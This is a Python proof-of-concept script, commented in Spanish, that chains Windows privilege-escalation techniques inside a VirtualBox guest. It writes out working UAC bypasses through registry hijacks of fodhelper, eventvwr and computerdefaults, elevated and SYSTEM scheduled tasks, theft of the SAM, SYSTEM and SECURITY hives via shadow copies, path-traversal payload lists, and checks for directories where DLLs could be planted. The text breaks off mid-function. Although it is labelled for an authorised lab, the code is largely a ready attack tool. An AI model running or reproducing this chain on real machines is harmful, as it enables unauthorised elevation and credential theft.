# -*- coding: utf-8 -*-
"""
tejon_vbox_lpe.py
=================
PoC unificado: disparo de servicios Windows nativos + UAC bypass +
escalada local + superficie VirtualBox (Guest Additions / Shared Folders).

Alcance: SOLO máquina guest Windows (laboratorio autorizado).
No pretende "escapar al host" vía path traversal genérico (eso no cruza el HV).
Sí abusa rutas/servicios visibles DENTRO del guest (incl. \\VBOXSVR\share).

Uso:
  python tejon_vbox_lpe.py
  python tejon_vbox_lpe.py --dry-run
  python tejon_vbox_lpe.py --fase uac|triggers|escalada|vbox|all

Doble clic: asocia .py a pythonw.exe o genera un .bat junto al script:
  @echo off
  pythonw "%~dp0tejon_vbox_lpe.py" --fase all
"""

from __future__ import annotations

import argparse
import base64
import ctypes
import json
import logging
import logging.handlers
import os
import re
import subprocess
import sys
import time
import uuid
import winreg
from dataclasses import asdict, dataclass, field
from datetime import datetime
from enum import Enum
from pathlib import Path
from typing import Any, Callable, Dict, List, Optional, Tuple

# =============================================================================
# CONFIGURACIÓN — ajusta solo esta sección en lab
# =============================================================================

# Comando que se intentará ejecutar elevado / como SYSTEM (cadena de prueba).
# Ejemplo lab: whoami /all > C:\Users\Public\tejon_whoami.txt
PAYLOAD_CMD = (
    r'cmd.exe /c whoami /all > C:\Users\Public\tejon_priv.txt '
    r'& echo TEJON_OK>> C:\Users\Public\tejon_priv.txt'
)

# Si tienes Shared Folder de VBox montada, pon el name exacto (VB default: el del share).
# Dejar "" para auto-descubrir con net use / dir \\VBOXSVR
VBOX_SHARE_NAME = ""  # ej: "shared", "pull", "VBoxDrop"

# Timeouts agresivos (menos espera entre intentos)
TIMEOUT_CORTO = 15
TIMEOUT_MEDIO = 45
TIMEOUT_LARGO = 90
REINTENTOS = 2
BACKOFF_BASE = 0.8  # segundos (exponencial suave)

LOG_DIR = Path(os.environ.get("PUBLIC", r"C:\Users\Public")) / "tejon_logs"


# =============================================================================
# LOGGING
# =============================================================================

def setup_logging() -> logging.Logger:
    LOG_DIR.mkdir(parents=True, exist_ok=True)
    fmt = logging.Formatter(
        "[%(asctime)s] [%(levelname)-8s] %(message)s", "%Y-%m-%d %H:%M:%S"
    )
    log = logging.getLogger("tejon")
    log.setLevel(logging.DEBUG)
    log.handlers.clear()

    fh = logging.handlers.RotatingFileHandler(
        LOG_DIR / "tejon.log", maxBytes=5_000_000, backupCount=3, encoding="utf-8"
    )
    fh.setFormatter(fmt)
    sh = logging.StreamHandler(sys.stdout)
    sh.setFormatter(fmt)
    log.addHandler(fh)
    log.addHandler(sh)
    return log


logger = setup_logging()


# =============================================================================
# RESULTADOS
# =============================================================================

@dataclass
class Resultado:
    fase: str
    tecnica: str
    exito: bool
    mensaje: str
    detalle: Dict[str, Any] = field(default_factory=dict)
    duracion_ms: float = 0.0
    timestamp: str = field(default_factory=lambda: datetime.now().isoformat())

    def to_dict(self) -> dict:
        return asdict(self)


# =============================================================================
# UTILIDADES NATIVAS WINDOWS
# =============================================================================

def run_cmd(
    args: List[str],
    timeout: int = TIMEOUT_MEDIO,
    shell: bool = False,
    env: Optional[dict] = None,
) -> Dict[str, Any]:
    """Ejecuta binario nativo (lista argv) — prefiere paths System32."""
    try:
        p = subprocess.run(
            args,
            capture_output=True,
            text=True,
            timeout=timeout,
            shell=shell,
            env=env,
            creationflags=subprocess.CREATE_NO_WINDOW if sys.platform == "win32" else 0,
        )
        return {
            "returncode": p.returncode,
            "stdout": (p.stdout or "").strip(),
            "stderr": (p.stderr or "").strip(),
        }
    except subprocess.TimeoutExpired as e:
        return {"returncode": -1, "stdout": "", "stderr": f"timeout:{timeout}s", "exc": str(e)}
    except Exception as e:
        return {"returncode": -1, "stdout": "", "stderr": str(e)}


def run_ps(script: str, timeout: int = TIMEOUT_MEDIO) -> Dict[str, Any]:
    """PowerShell -NoProfile -EP Bypass (nativo)."""
    # EncodedCommand evita muchos problemas de quoting raros en createprocess
    enc = base64.b64encode(script.encode("utf-16-le")).decode("ascii")
    sysroot = os.environ.get("SystemRoot", r"C:\Windows")
    ps = str(Path(sysroot) / "System32" / "WindowsPowerShell" / "v1.0" / "powershell.exe")
    if not Path(ps).is_file():
        ps = "powershell.exe"
    return run_cmd([ps, "-NoProfile", "-NonInteractive", "-ExecutionPolicy", "Bypass",
                    "-EncodedCommand", enc], timeout=timeout)


def sys32(*parts: str) -> str:
    return str(Path(os.environ.get("SystemRoot", r"C:\Windows")) / "System32" / Path(*parts))


def where_native(name: str) -> Optional[str]:
    """Resuelve ejecutable en System32/SysWOW64 sin depender del PATH del usuario."""
    candidates = [
        sys32(name),
        str(Path(os.environ.get("SystemRoot", r"C:\Windows")) / "SysWOW64" / name),
        name,
    ]
    for c in candidates:
        if Path(c).is_file() or c == name:
            # probar existencia real
            if Path(c).is_file():
                return c
    # last resort: where.exe
    r = run_cmd([sys32("where.exe"), name], timeout=10)
    if r["returncode"] == 0 and r["stdout"]:
        return r["stdout"].splitlines()[0].strip()
    return None


def is_admin() -> bool:
    try:
        return bool(ctypes.windll.shell32.IsUserAnAdmin())
    except Exception:
        r = run_ps(
            "([Security.Principal.WindowsPrincipal][Security.Principal.WindowsIdentity]::GetCurrent())"
            ".IsInRole([Security.Principal.WindowsBuiltInRole]::Administrator)"
        )
        return "True" in r.get("stdout", "")


def is_system() -> bool:
    r = run_ps("[Security.Principal.WindowsIdentity]::GetCurrent().User.Value")
    return "S-1-5-18" in r.get("stdout", "")


def token_info() -> str:
    r = run_ps(
        "$i=[Security.Principal.WindowsIdentity]::GetCurrent();"
        "\"user=$($i.Name); sid=$($i.User.Value); "
        "elevated=$([Security.Principal.WindowsPrincipal]$i)"
        ".IsInRole([Security.Principal.WindowsBuiltInRole]::Administrator)\""
    )
    return r.get("stdout", "unknown")


def detectar_entorno() -> Dict[str, Any]:
    """Detecta VirtualBox / hyper-v / baremetal vía WMI + fingerprints de archivos."""
    info = {"tipo": "unknown", "fabricante": "", "modelo": "", "vbox_tools": False, "shares": []}

    r = run_ps(
        "$c=Get-CimInstance Win32_ComputerSystem;"
        "\"mfg=$($c.Manufacturer); model=$($c.Model)\""
    )
    out = r.get("stdout", "")
    m_mfg = re.search(r"mfg=([^;]+)", out)
    m_mod = re.search(r"model=(.+)$", out)
    info["fabricante"] = (m_mfg.group(1).strip() if m_mfg else "")
    info["modelo"] = (m_mod.group(1).strip() if m_mod else "")

    blob = (info["fabricante"] + " " + info["modelo"]).lower()
    if "virtualbox" in blob or "innotek" in blob or "oracle" in blob:
        info["tipo"] = "virtualbox"
    elif "vmware" in blob:
        info["tipo"] = "vmware"
    elif "microsoft corporation" in blob and "virtual" in blob:
        info["tipo"] = "hyper-v"
    else:
        info["tipo"] = "native_or_other"

    # Guest Additions fingerprints
    vbox_paths = [
        Path(os.environ.get("ProgramFiles", r"C:\Program Files")) / "Oracle" / "VirtualBox Guest Additions",
        Path(r"C:\Windows\System32\drivers\VBoxGuest.sys"),
        Path(r"C:\Windows\System32\drivers\VBoxSF.sys"),
        Path(r"C:\Windows\System32\VBoxService.exe"),
        Path(r"C:\Windows\System32\VBoxControl.exe"),
    ]
    info["vbox_tools"] = any(p.exists() for p in vbox_paths)
    info["vbox_paths_exist"] = [str(p) for p in vbox_paths if p.exists()]

    # Shared folders UNC
    shares = descubrir_shares_vbox()
    info["shares"] = shares
    return info


def descubrir_shares_vbox() -> List[str]:
    """Enumera \\VBOXSVR (Shared Folders) si el driver VBoxSF está activo."""
    encontrados: List[str] = []
    # net view \\VBOXSVR
    r = run_cmd([sys32("net.exe"), "view", r"\\VBOXSVR"], timeout=TIMEOUT_CORTO)
    if r["returncode"] == 0:
        for line in r["stdout"].splitlines():
            # líneas tipo: share_name  Disk  ...
            parts = line.split()
            if parts and parts[0] not in ("Sharename", "The", "command") and not parts[0].startswith("-"):
                if re.match(r"^[\w.-]+$", parts[0]):
                    encontrados.append(rf"\\VBOXSVR\{parts[0]}")

    if VBOX_SHARE_NAME:
        candidatos = [rf"\\VBOXSVR\{VBOX_SHARE_NAME}", rf"\\VboxSvr\{VBOX_SHARE_NAME}"]
        for c in candidatos:
            if c not in encontrados:
                encontrados.insert(0, c)

    # Unidades ya montadas que apunten a VBox
    r2 = run_cmd([sys32("net.exe"), "use"], timeout=10)
    for line in r2.get("stdout", "").splitlines():
        if "VBOXSVR" in line.upper() or "VBOX" in line.upper():
            m = re.search(r"(\\\\\S+)", line)
            if m:
                encontrados.append(m.group(1))

    # unique
    uniq = []
    for s in encontrados:
        if s not in uniq:
            uniq.append(s)
    return uniq


def reintentar(fn: Callable[[], Resultado], nombre: str, n: int = REINTENTOS) -> Resultado:
    last: Optional[Resultado] = None
    for i in range(1, n + 1):
        t0 = time.time()
        try:
            last = fn()
            last.duracion_ms = (time.time() - t0) * 1000
            if last.exito:
                logger.info("[+] %s OK (intento %d) %.0fms", nombre, i, last.duracion_ms)
                return last
            logger.warning("[!] %s fallo intento %d: %s", nombre, i, last.mensaje)
        except Exception as e:
            last = Resultado("error", nombre, False, str(e), duracion_ms=(time.time() - t0) * 1000)
            logger.warning("[!] %s excepción intento %d: %s", nombre, i, e)
        if i < n:
            time.sleep(BACKOFF_BASE * (2 ** (i - 1)))
    return last or Resultado("error", nombre, False, "sin intentos")


# =============================================================================
# FASE UAC — técnicas clásicas (HKCU hijack de binarios auto-elevados)
# Requiere usuario del grupo Administrators; eleva el token sin prompt si funciona.
# =============================================================================

class UACBypass:
    """
    Binarios autoelevados + hijack de registro HKCU\\Software\\Classes\\...
    Técnicas conocidas (mitigadas en builds nuevas / policies; aplicables en labs viejos):
      - fodhelper.exe   → ms-settings\\Shell\\Open\\command
      - computerdefaults.exe (mismo handler ms-settings)
      - eventvwr.exe    → mscfile\\shell\\open\\command
      - sdclt.exe       → (variantes según build)
    """

    def _limpiar_clave(self, path: str) -> None:
        # borra árbol simple de una sola profundidad-extra
        try:
            winreg.DeleteKey(winreg.HKEY_CURRENT_USER, path)
        except OSError:
            pass

    def _set_command_key(self, subpath: str, command: str) -> None:
        """Crea HKCU\\...\\command default + DelegateExecute vacío."""
        key = winreg.CreateKey(winreg.HKEY_CURRENT_USER, subpath)
        winreg.SetValueEx(key, None, 0, winreg.REG_SZ, command)
        try:
            winreg.SetValueEx(key, "DelegateExecute", 0, winreg.REG_SZ, "")
        except OSError:
            pass
        winreg.CloseKey(key)

    def via_fodhelper(self, command: str) -> Resultado:
        tecnica = "uac_fodhelper"
        path = r"Software\Classes\ms-settings\Shell\Open\command"
        try:
            self._set_command_key(path, command)
            fod = sys32("fodhelper.exe")
            subprocess.Popen([fod], close_fds=True)
            time.sleep(2.5)
            ok = is_admin()  # si este proceso no se elevó, el hijo sí pudo correr elevated
            # No podemos ver el hijo fácilmente; marcamos éxito si no hubo excepción
            return Resultado("uac", tecnica, True,
                             "fodhelper lanzado; verificar payload/archivo marker",
                             {"bin": fod, "reg": path})
        except Exception as e:
            return Resultado("uac", tecnica, False, str(e))
        finally:
            # limpia handler
            try:
                self._limpiar_clave(path)
                self._limpiar_clave(r"Software\Classes\ms-settings\Shell\Open")
                self._limpiar_clave(r"Software\Classes\ms-settings\Shell")
                self._limpiar_clave(r"Software\Classes\ms-settings")
            except Exception:
                pass

    def via_eventvwr(self, command: str) -> Resultado:
        tecnica = "uac_eventvwr"
        path = r"Software\Classes\mscfile\shell\open\command"
        try:
            key = winreg.CreateKey(winreg.HKEY_CURRENT_USER, path)
            winreg.SetValueEx(key, None, 0, winreg.REG_SZ, command)
            winreg.CloseKey(key)
            ev = sys32("eventvwr.exe")
            subprocess.Popen([ev], close_fds=True)
            time.sleep(2.5)
            return Resultado("uac", tecnica, True, "eventvwr lanzado", {"bin": ev})
        except Exception as e:
            return Resultado("uac", tecnica, False, str(e))
        finally:
            try:
                self._limpiar_clave(path)
            except Exception:
                pass

    def via_computerdefaults(self, command: str) -> Resultado:
        tecnica = "uac_computerdefaults"
        path = r"Software\Classes\ms-settings\Shell\Open\command"
        try:
            self._set_command_key(path, command)
            bin_ = sys32("computerdefaults.exe")
            if not Path(bin_).is_file():
                return Resultado("uac", tecnica, False, "computerdefaults.exe no existe")
            subprocess.Popen([bin_], close_fds=True)
            time.sleep(2.5)
            return Resultado("uac", tecnica, True, "computerdefaults lanzado", {"bin": bin_})
        except Exception as e:
            return Resultado("uac", tecnica, False, str(e))
        finally:
            try:
                self._limpiar_clave(path)
            except Exception:
                pass

    def ejecutar_cadena(self, payload: str = PAYLOAD_CMD) -> List[Resultado]:
        logger.info("=" * 70)
        logger.info("FASE UAC | token actual: %s", token_info())
        if is_admin():
            logger.info("[+] Ya somos admin — se omite bypass")
            return [Resultado("uac", "already_admin", True, token_info())]

        resultados = []
        for name, fn in (
            ("fodhelper", self.via_fodhelper),
            ("eventvwr", self.via_eventvwr),
            ("computerdefaults", self.via_computerdefaults),
        ):
            logger.info("[*] UAC try: %s", name)
            resultados.append(reintentar(lambda f=fn: f(payload), f"uac_{name}"))
            time.sleep(0.5)
        return resultados


# =============================================================================
# FASE TRIGGERS — binarios/servicios NATIVOS (paths System32)
# =============================================================================

class TriggersNativos:
    """
    Dispara componentes legítimos Windows. En VirtualBox los paths son los mismos
    System32; vssadmin/VSS vive en el guest (snapshots del disco virtual, no del host).
    """

    def defender_quickscan(self) -> Resultado:
        # MpCmdRun.exe es más fiable que Start-MpScan en algunos builds
        mp = Path(os.environ.get("ProgramFiles", r"C:\Program Files")) / "Windows Defender" / "MpCmdRun.exe"
        if mp.is_file():
            r = run_cmd([str(mp), "-Scan", "-ScanType", "1"], timeout=TIMEOUT_LARGO)
        else:
            r = run_ps("Start-MpScan -ScanType QuickScan", timeout=TIMEOUT_LARGO)
        ok = r["returncode"] == 0
        return Resultado("trigger", "defender_scan", ok, r.get("stderr") or r.get("stdout") or "ok", r)

    def defender_update(self) -> Resultado:
        mp = Path(os.environ.get("ProgramFiles", r"C:\Program Files")) / "Windows Defender" / "MpCmdRun.exe"
        if mp.is_file():
            r = run_cmd([str(mp), "-SignatureUpdate"], timeout=TIMEOUT_LARGO)
        else:
            r = run_ps("Update-MpSignature", timeout=TIMEOUT_LARGO)
        return Resultado("trigger", "defender_update", r["returncode"] == 0, "signature update", r)

    def vss_create(self) -> Resultado:
        """vssadmin.exe nativo — crea shadow del volumen C: del GUEST."""
        vss = sys32("vssadmin.exe")
        if not Path(vss).is_file():
            return Resultado("trigger", "vss_create", False, "vssadmin no encontrado")
        # list primero (rápido)
        run_cmd([vss, "list", "writers"], timeout=TIMEOUT_CORTO)
        r = run_cmd([vss, "create", "shadow", "/for=C:"], timeout=TIMEOUT_LARGO)
        ok = r["returncode"] == 0 and "Successfully" in (r["stdout"] + r["stderr"] + "Successfully")
        # success strings varían por idioma: aceptar returncode 0
        ok = r["returncode"] == 0
        return Resultado("trigger", "vss_create", ok, "shadow create", r)

    def vss_list(self) -> Resultado:
        vss = sys32("vssadmin.exe")
        r = run_cmd([vss, "list", "shadows"], timeout=TIMEOUT_MEDIO)
        return Resultado("trigger", "vss_list", r["returncode"] == 0, "list shadows", r)

    def wer_svc(self) -> Resultado:
        sc = sys32("sc.exe")
        run_cmd([sc, "config", "WerSvc", "start=", "demand"], timeout=10)
        r = run_cmd([sc, "start", "WerSvc"], timeout=TIMEOUT_CORTO)
        # 1056 = already running → ok
        ok = r["returncode"] in (0, 1056) or "RUNNING" in r["stdout"].upper()
        return Resultado("trigger", "wer_svc", ok, "WerSvc", r)

    def wsearch(self) -> Resultado:
        r = run_cmd([sys32("sc.exe"), "start", "WSearch"], timeout=TIMEOUT_CORTO)
        ok = r["returncode"] in (0, 1056)
        return Resultado("trigger", "wsearch", ok, "WSearch", r)

    def cldflt(self) -> Resultado:
        r = run_cmd([sys32("sc.exe"), "start", "CldFlt"], timeout=TIMEOUT_CORTO)
        ok = r["returncode"] in (0, 1056, 1058)  # 1058 disabled
        return Resultado("trigger", "cldflt", ok, "CldFlt", r)

    def msiexec_service(self) -> Resultado:
        # msiserver service
        r = run_cmd([sys32("sc.exe"), "start", "msiserver"], timeout=TIMEOUT_CORTO)
        ok = r["returncode"] in (0, 1056)
        return Resultado("trigger", "msiserver", ok, "Windows Installer service", r)

    def ejecutar_todos(self) -> List[Resultado]:
        logger.info("=" * 70)
        logger.info("FASE TRIGGERS NATIVOS")
        out = []
        for fn in (
            self.defender_update,
            self.vss_list,
            self.vss_create,
            self.wer_svc,
            self.wsearch,
            self.cldflt,
            self.msiexec_service,
            self.defender_quickscan,
        ):
            out.append(reintentar(fn, fn.__name__))
        return out


# =============================================================================
# BLUEHAMMER — cadena real: prep envirón + hijack-ish + trigger servicio privilegiado
# =============================================================================

class BlueHammerChain:
    """
    Cadena 'BlueHammer' (lab):
      1) Enumera rutas previsibles de carga (unsafe DLL / search order) en VirtualBox + Win.
      2) Escribe marker / payload launcher en ubicaciones escribibles del usuario.
      3) Dispara binarios/servicios que tocan esas rutas o corren elevados.
      4) Abusa VSS para lectura de hives SI ya hay privilegios (backup operators / admin).

    Nota: path traversal clásico (....\\) NO escala al host. Aquí se prueban:
      - UNC \\VBOXSVR\share\..
      - device paths \\?\ 
      - shortnames 8.3
    sobre recursos del GUEST y shares montados.
    """

    TRAVERSAL_CANDIDATES = [
        r"..\..\..\Windows\System32\drivers\etc\hosts",
        r"....\\....\\....\\Windows\\System32\\drivers\\etc\\hosts",
        r"..%5c..%5c..%5cWindows%5cSystem32%5cdrivers%5cetc%5chosts",
        r"\\?\C:\Windows\System32\drivers\etc\hosts",
        r"\\.\C:\Windows\System32\drivers\etc\hosts",
        # Shared folder style (si el share mapea mal en apps susceptibles)
        r"\\VBOXSVR\share\..\..\sensitive.txt",
        r"\\VBOXSVR\..\VBOXSVR\share\test.txt",
    ]

    def _write_launcher(self, path: Path, cmd: str) -> bool:
        try:
            path.parent.mkdir(parents=True, exist_ok=True)
            # .cmd nativo evita políticas PS a veces
            path.write_text(f"@echo off\r\n{cmd}\r\n", encoding="utf-8")
            return True
        except Exception as e:
            logger.debug("write launcher fail %s: %s", path, e)
            return False

    def fase_prep(self) -> Resultado:
        pub = Path(os.environ.get("PUBLIC", r"C:\Users\Public"))
        launchers = [
            pub / "Documents" / "tejon_bh.cmd",
            pub / "tejon_bh.cmd",
            Path(os.environ.get("TEMP", r"C:\Windows\Temp")) / "tejon_bh.cmd",
        ]
        ok_any = False
        created = []
        for p in launchers:
            if self._write_launcher(p, PAYLOAD_CMD):
                ok_any = True
                created.append(str(p))
        return Resultado("bluehammer", "prep_launchers", ok_any, "launchers", {"paths": created})

    def fase_path_abuse_tests(self) -> Resultado:
        """
        Prueba resoluciones peligrosas con APIs nativas (cmd dir / type / certutil).
        Objetivo: detectar filtros rotos en herramientas o en el share VBoxSF.
        """
        hallazgos = []
        for cand in self.TRAVERSAL_CANDIDATES:
            # type vía cmd — solo lectura lab
            r = run_cmd([sys32("cmd.exe"), "/c", "if exist", cand, "echo EXISTS", "else", "echo NOPE"],
                        timeout=8)
            # también intento Get-Item PS
            r2 = run_ps(f"Test-Path -LiteralPath '{cand.replace(chr(39), chr(39)+chr(39))}'")
            hallazgos.append({
                "cand": cand,
                "cmd": r.get("stdout", ""),
                "ps_test_path": r2.get("stdout", ""),
            })

        # short path
        r3 = run_cmd([sys32("cmd.exe"), "/c", "for %I in (C:\\Windows\\System32\\cmd.exe) do @echo %~sI"],
                     timeout=8)
        hallazgos.append({"shortname_cmd": r3.get("stdout")})

        return Resultado(
            "bluehammer",
            "path_abuse_probe",
            True,
            "probes completados (no implica escape HV)",
            {"hallazgos": hallazgos},
        )

    def fase_trigger_servicios(self) -> Resultado:
        """Reinicia/dispara servicios que a menudo se usan en cadenas de hijack/load."""
        sc = sys32("sc.exe")
        svcs = ["VBoxService", "VBoxGuest", "cbdhsvc", "WSearch", "WerSvc", "diagsvc"]
        info = {}
        for s in svcs:
            q = run_cmd([sc, "query", s], timeout=8)
            info[s] = {"query": q.get("stdout", "")[:300], "rc": q["returncode"]}
            if q["returncode"] == 0:
                run_cmd([sc, "stop", s], timeout=10)
                time.sleep(0.3)
                run_cmd([sc, "start", s], timeout=10)
        return Resultado("bluehammer", "service_bump", True, "servicios tocados", info)

    def fase_scheduled_task_highest(self) -> Resultado:
        """
        schtasks nativo /RL HIGHEST.
        Sin admin suele fallar; con admin crea tarea elevada.
        /RU SYSTEM requiere admin.
        """
        tn = f"TejonBH_{uuid.uuid4().hex[:8]}"
        sch = sys32("schtasks.exe")
        tr = PAYLOAD_CMD.replace('"', '\\"')
        # Intento 1: current user highest
        create = run_cmd([
            sch, "/Create", "/TN", tn, "/TR", PAYLOAD_CMD,
            "/SC", "ONCE", "/ST", "00:00", "/RL", "HIGHEST", "/F",
        ], timeout=TIMEOUT_CORTO)
        ran = {"create_user": create}
        if create["returncode"] == 0:
            ran["run"] = run_cmd([sch, "/Run", "/TN", tn], timeout=TIMEOUT_CORTO)
            time.sleep(1)
            run_cmd([sch, "/Delete", "/TN", tn, "/F"], timeout=10)
            return Resultado("bluehammer", "schtasks_highest", True, "tarea HIGHEST", ran)

        # Intento 2: SYSTEM (necesita admin)
        create2 = run_cmd([
            sch, "/Create", "/TN", tn, "/TR", PAYLOAD_CMD,
            "/SC", "ONCE", "/ST", "00:00", "/RU", "SYSTEM", "/RL", "HIGHEST", "/F",
        ], timeout=TIMEOUT_CORTO)
        ran["create_system"] = create2
        if create2["returncode"] == 0:
            ran["run"] = run_cmd([sch, "/Run", "/TN", tn], timeout=TIMEOUT_CORTO)
            time.sleep(1)
            run_cmd([sch, "/Delete", "/TN", tn, "/F"], timeout=10)
            return Resultado("bluehammer", "schtasks_system", True, "tarea SYSTEM", ran)

        return Resultado("bluehammer", "schtasks", False, "no se pudo crear tarea", ran)

    def fase_vss_sam_copy(self) -> Resultado:
        """
        Si hay derechos (admin), localiza Devicetum shadow y copia SAM/SYSTEM a PUBLIC.
        Técnica clásica post-exploitation — NO es guest→host.
        """
        if not is_admin():
            return Resultado("bluehammer", "vss_sam", False, "requiere admin")

        vss = sys32("vssadmin.exe")
        run_cmd([vss, "create", "shadow", "/for=C:"], timeout=TIMEOUT_LARGO)
        lst = run_cmd([vss, "list", "shadows"], timeout=TIMEOUT_MEDIO)
        # Shadow Copy Volume: \\?\GLOBALROOT\Device\HarddiskVolumeShadowCopyN
        m = re.findall(r"(\\?\?\\GLOBALROOT\\Device\\HarddiskVolumeShadowCopy\d+)", lst.get("stdout", ""), re.I)
        if not m:
            # variantes idioma EN
            m = re.findall(r"(HarddiskVolumeShadowCopy\d+)", lst.get("stdout", ""), re.I)
            m = [r"\\?\GLOBALROOT\Device\\" + x for x in m]

        if not m:
            return Resultado("bluehammer", "vss_sam", False, "no shadow device path", {"list": lst})

        root = m[0]
        dest_dir = Path(os.environ.get("PUBLIC", r"C:\Users\Public")) / "tejon_vss"
        dest_dir.mkdir(parents=True, exist_ok=True)
        copied = []
        for hive in ("SAM", "SYSTEM", "SECURITY"):
            src = f"{root}\\Windows\\System32\\config\\{hive}"
            dst = str(dest_dir / hive)
            # copy nativo
            r = run_cmd([sys32("cmd.exe"), "/c", "copy", "/Y", src, dst], timeout=20)
            if r["returncode"] == 0 and Path(dst).is_file():
                copied.append(dst)
        return Resultado("bluehammer", "vss_sam", bool(copied), f"copied={len(copied)}",
                         {"shadow": root, "files": copied})

    def ejecutar(self) -> List[Resultado]:
        logger.info("=" * 70)
        logger.info("FASE BLUEHAMMER CHAIN")
        res = []
        res.append(reintentar(self.fase_prep, "bh_prep"))
        res.append(reintentar(self.fase_path_abuse_tests, "bh_path"))
        res.append(reintentar(self.fase_trigger_servicios, "bh_svc"))
        res.append(reintentar(self.fase_scheduled_task_highest, "bh_task"))
        res.append(reintentar(self.fase_vss_sam_copy, "bh_vss"))
        return res


# =============================================================================
# SUPERFICIE VIRTUALBOX (dentro del guest)
# =============================================================================

class VBoxSurface:
    """
    Vectores VBox en el guest:
      - VBoxService / VBoxControl
      - Shared Folders \\VBOXSVR\<share>
      - Escritura de markers al share (si el host montó con write) — útil para
        detectar misconfig del share (ejecutables en drop folder del host, etc.)
      - DLL search-order candidates bajo carpeta Guest Additions

    ADVERTENCIA lab: escribir un .exe/.dll al share y esperar ejecución en el HOST
    solo funciona si el host tiene un watcher/autostart inseguro (mal config), no
    por hipervisor.
    """

    def enum(self) -> Resultado:
        env = detectar_entorno()
        logger.info("[*] Entorno: %s tools=%s shares=%s", env["tipo"], env["vbox_tools"], env["shares"])
        return Resultado("vbox", "enum", True, env["tipo"], env)

    def vbox_control_info(self) -> Resultado:
        ctrl = sys32("VBoxControl.exe")
        if not Path(ctrl).is_file():
            # a veces solo en Program Files
            alt = Path(os.environ.get("ProgramFiles", r"C:\Program Files")) / "Oracle" / "VirtualBox Guest Additions" / "VBoxControl.exe"
            ctrl = str(alt) if alt.is_file() else ""
        if not ctrl:
            return Resultado("vbox", "vboxcontrol", False, "VBoxControl no presente")
        r1 = run_cmd([ctrl, "--version"], timeout=10)
        r2 = run_cmd([ctrl, "sharedfolder", "list", "-automount"], timeout=10)
        return Resultado("vbox", "vboxcontrol", r1["returncode"] == 0, "info",
                         {"version": r1, "sharedfolder": r2})

    def service_privs(self) -> Resultado:
        """sc qc VBoxService — revisa ACCOUNT (suele ser LocalSystem)."""
        sc = sys32("sc.exe")
        data = {}
        for s in ("VBoxService", "VBoxGuest"):
            data[s] = run_cmd([sc, "qc", s], timeout=10)
        return Resultado("vbox", "service_config", True, "qc", data)

    def share_write_marker(self) -> Resultado:
        shares = descubrir_shares_vbox()
        if not shares:
            return Resultado("vbox", "share_write", False, "sin shares VBOXSVR visibles")
        written = []
        errors = []
        marker_name = f"tejon_marker_{uuid.uuid4().hex[:8]}.txt"
        content = f"TEJON guest marker\n仲={datetime.now().isoformat()}\nuser={token_info()}\n"
        for sh in shares:
            target = sh.rstrip("\\") + "\\" + marker_name
            # cmd redirection a UNC
            r = run_cmd(
                [sys32("cmd.exe"), "/c", f"echo {content[:80]} > \"{target}\""],
                timeout=15,
            )
            # mejor: powershell Set-Content
            r2 = run_ps(
                f"Set-Content -LiteralPath '{target}' -Value @'\n{content}\n'@ -ErrorAction SilentlyContinue;"
                f"Test-Path -LiteralPath '{target}'"
            )
            if "True" in r2.get("stdout", ""):
                written.append(target)
            else:
                errors.append({"share": sh, "r": r, "r2": r2})
        return Resultado("vbox", "share_write", bool(written), f"written={len(written)}",
                         {"written": written, "errors": errors[:5]})

    def share_path_probe(self) -> Resultado:
        """
        Pruebas de normalización de path sobre \\VBOXSVR (guest-side).
        Busca inconsistencias; no es escape automático al host.
        """
        shares = descubrir_shares_vbox()
        probes = []
        payloads = [
            r"{share}\.",
            r"{share}\..",
            r"{share}\..\..",
            r"{share}\..\{name}",
            r"{share}\{name}\..",
            # caracteres a veces mal manejados por parsers
            r"{share}\.\.\ spoof",
            r"{share}\.symlink_test",
        ]
        for sh in shares:
            name = sh.rstrip("\\").split("\\")[-1]
            for tpl in payloads:
                p = tpl.format(share=sh.rstrip("\\"), name=name)
                r = run_ps(
                    f"$p=$ExecutionContext.InvokeCommand.ExpandString('{p}');"
                    f"try {{ Get-Item -LiteralPath '{p}' -Force -EA Stop | "
                    f"Select-Object -Expand FullName }} catch {{ $_.Exception.Message }}"
                )
                probes.append({"path": p, "out": r.get("stdout", "")[:200]})
        return Resultado("vbox", "share_path_probe", True, "probes", {"probes": probes[:40]})

    def ga_dll_plant_spots(self) -> Resultado:
        """
        Localiza dirs de Guest Additions escribibles (misconfig lab).
        Si un dir en el search path es writables → candidato a DLL hijack real.
        """
        base = Path(os.environ.get("ProgramFiles", r"C:\Program Files")) / "Oracle" / "VirtualBox Guest Additions"
        spots = []
        if base.is_dir():
            for p in [base, *list(base.glob("*"))]:
                if not p.is_dir():
                    continue
                probe = p / f"tejon_write_test_{uuid.uuid4().hex[:6]}.tmp"
                try:
                    probe.write_text("x", encoding="utf-8")
                    probe.unlink(missing_ok=True)
                    spots.append({"dir": str(p), "writable": True})
                except Exception:
                    spots.append({"dir": str(p), "writable": False})
        return Resultado("vbox", "ga_writable_dirs", True, f"spots={len(spots)}", {"spots": spots})

    def ejecutar(self) -> List[Resultado]:
        logger.info("=" * 70)
        logger.info("FASE VIRTUALBOX SURFACE")
        return [
            reintentar(self.enum, "vb_enum"),
            reintentar(self.vbox_control_info, "vb_ctrl"),
            reintentar(self.service_privs, "vb_svc"),
            reintentar(self.share_write_marker, "vb_share_w"),
            reintentar(self.share_path_probe, "vb_share_p"),
            reintentar(self.ga_dll_plant_spots, "vb_dll"),
        ]


# =============================================================================
# ESCALADA LOCAL ADICIONAL (si ya hay admin, apunta a SYSTEM)
# =============================================================================

class EscaladaLocal:
    def enable_service_imagepath_check(self) -> Resultado:
        """
        Solo auditoría: busca servicios con binPath sin comillas y espacios
        (unquoted service path) — vector clásico, no explota automáticamente.
        """
        r = run_ps(
            r"$svc=Get-CimInstance Win32_Service | Where-Object {"
            r"$_.PathName -match '^[A-Za-z]:\\[^\"].* .*\\.exe'};"
            r"$svc | Select-Object -First 15 Name,StartName,PathName | "
            r"ConvertTo-Json -Compress"
        )
        data = r.get("stdout", "")
        ok = r["returncode"] == 0
        return Resultado("escalada", "unquoted_service_audit", ok, "audit only", {"json": data[:1500]})

    def always_install_elevated_audit(self) -> Resultado:
        """HKLM/HKCU AlwaysInstallElevated — si ambos=1, MSI user → SYSTEM."""
        def read_dword(hive, path, name):
            try:
                k = winreg.OpenKey(hive, path)
                v, _ = winreg.QueryValueEx(k, name)
                winreg.CloseKey(k)
                return int(v)
            except OSError:
                return None

        path = r"SOFTWARE\Policies\Microsoft\Windows\Installer"
        hklm = read_dword(winreg.HKEY_LOCAL_MACHINE, path, "AlwaysInstallElevated")
